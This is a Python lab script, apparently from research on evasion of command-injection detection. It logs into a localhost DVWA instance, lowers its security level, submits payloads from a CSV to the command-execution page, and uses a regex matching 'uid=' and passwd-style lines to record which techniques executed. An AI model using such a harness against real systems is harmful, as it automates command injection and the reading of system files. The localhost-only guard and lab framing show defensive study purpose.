"""Gui payload ne tranh vao DVWA trong lab CACH LY, xac minh lenh co THUC SU chay khong,"""
import argparse
import re
import time
from pathlib import Path

import pandas as pd
import requests

ROOT = Path(__file__).resolve().parents[2]
CSV = ROOT / "data/evasion/evasion_candidates.csv"

PROOF = re.compile(r"uid=\d+\(|gid=\d+\(|root:.*:0:0:|T05MARKER|Linux [\w.-]+ \d|"
                   r"GNU/Linux|/usr/sbin|/home/|total \d+\s", re.I)
TOKEN = re.compile(r"user_token'\s+value='([0-9a-f]+)'")

def dvwa_session(base, user="admin", password="password"):
    s = requests.Session()
    r = s.get(f"{base}/login.php", timeout=10)
    tok = TOKEN.search(r.text)
    data = {"username": user, "password": password, "Login": "Login"}
    if tok:
        data["user_token"] = tok.group(1)
    s.post(f"{base}/login.php", data=data, timeout=10)

    r = s.get(f"{base}/security.php", timeout=10)
    m = TOKEN.search(r.text)
    sd = {"security": "low", "seclev_submit": "Submit"}
    if m:
        sd["user_token"] = m.group(1)
    s.post(f"{base}/security.php", data=sd, timeout=10)
    s.cookies.set("security", "low")
    return s

def get_token(s, base):
    r = s.get(f"{base}/vulnerabilities/exec/", timeout=10)
    m = TOKEN.search(r.text)
    return m.group(1) if m else None

def try_payload(s, base, payload):
    token = get_token(s, base)
    data = {"ip": payload, "Submit": "Submit"}
    if token:
        data["user_token"] = token
    r = s.post(f"{base}/vulnerabilities/exec/", data=data, timeout=15)
    return (1 if PROOF.search(r.text) else 0), r.text

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:4280")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="password")
    a = ap.parse_args()
    if not a.base.startswith("http://127.0.0.1") and "localhost" not in a.base:
        raise SystemExit("CHAN AN TOAN: chi cho phep target 127.0.0.1/localhost trong lab.")
    df = pd.read_csv(CSV, dtype=str, keep_default_na=False)
    s = dvwa_session(a.base, a.user, a.password)
    print("Token trang exec lay duoc:", bool(get_token(s, a.base)))
    executed, ok = [], 0
    for i, row in enumerate(df.itertuples(index=False)):
        ex, body = try_payload(s, a.base, row.payload)
        executed.append(ex)
        ok += ex
        time.sleep(0.05)
        if (i + 1) % 50 == 0:
            print(f"  {i + 1}/{len(df)} | chay duoc {ok}")
    df["executed"] = executed
    df.to_csv(CSV, index=False, encoding="utf-8")
    print(f"Xong: {ok}/{len(df)} payload thuc su chay duoc lenh. Da cap nhat cot executed -> {CSV}")
    print(df.groupby("technique")["executed"].apply(lambda s: f"{(s.astype(int)).sum()}/{len(s)}").to_string())

if __name__ == "__main__":
    main()
